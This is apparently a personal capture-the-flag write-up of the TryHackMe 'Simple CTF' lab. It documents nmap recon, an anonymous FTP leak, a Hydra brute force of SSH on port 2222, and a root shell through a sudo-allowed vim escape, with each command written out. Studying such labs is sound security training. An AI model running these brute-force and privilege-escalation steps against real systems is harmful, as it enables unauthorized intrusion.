# Simple CTF

- **Platform:** TryHackMe
- **Difficulty:** Easy
- **Link:** https://tryhackme.com/room/easyctf
- **Plan phase:** 1.2 Easy CTFs I
- **Date:** 2026-12-09
- **Time spent:** ~10min

## SUMMARY
Linux box with FTP, HTTP and SSH on a non-standard port (2222). Anonymous FTP leaks a note revealing a username (mitch) and a weak, reused password. Brute-forcing SSH with Hydra gives a shell as mitch. A misconfigured sudo rule (vim as root, NOPASSWD) leads to root via GTFOBins.

## RECON

```bash
nmap -sC -sV <IP>
```

**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 21 | FTP | vsftpd 3.0.3 | Anonymous login allowed |
| 80 | HTTP | Apache 2.4.18 | robots.txt → /simple (CMS Made Simple) |
| 2222 | SSH | OpenSSH 7.2p2 | Non-standard port |

## ENUMERATION
- Anonymous FTP login → `/pub/ForMitch.txt`
- The note reveals: a user named **mitch** and a **weak password reused** for the system user
- Web app on `/simple` is **CMS Made Simple**, vulnerable to SQL injection (CVE-2019-9053)

```bash
ftp <IP>        # anonymous / (empty password)
# passive -> ls -> get ForMitch.txt
```

## INITIAL ACCESS (FOOTHOLD)
Knowing the username and that the password is weak, brute-forced SSH on port 2222:

```bash
hydra -l mitch -P /usr/share/wordlists/rockyou.txt ssh://<IP>:2222
```

Credentials found: `mitch:secret`. Logged in:

```bash
ssh mitch@<IP> -p 2222
```

User flag in `/home/mitch/user.txt`.

## PRIVILEGE ESCALATION
```bash
sudo -l
# (root) NOPASSWD: /usr/bin/vim
```

vim can spawn a shell; run as root it gives a root shell (GTFOBins):

```bash
sudo vim -c ':!/bin/bash'
whoami   # root
cat /root/root.txt
```

## FLAGS
- [x] user → /home/mitch/user.txt
- [x] root → /root/root.txt

## LESSONS LEARNED
- New technique or tool: Hydra for SSH brute force; GTFOBins to escalate from a sudo-allowed binary (vim).
- Mistake to avoid next time: used the wrong wordlist path at first — rockyou.txt is in `/usr/share/wordlists/`.
- Add to Obsidian notes: always check for services on non-standard ports (SSH on 2222); `sudo -l` → look the binary up on GTFOBins.

## REFERENCES
- https://tryhackme.com/room/easyctf
- https://gtfobins.github.io/gtfobins/vim/
- https://nvd.nist.gov/vuln/detail/CVE-2019-9053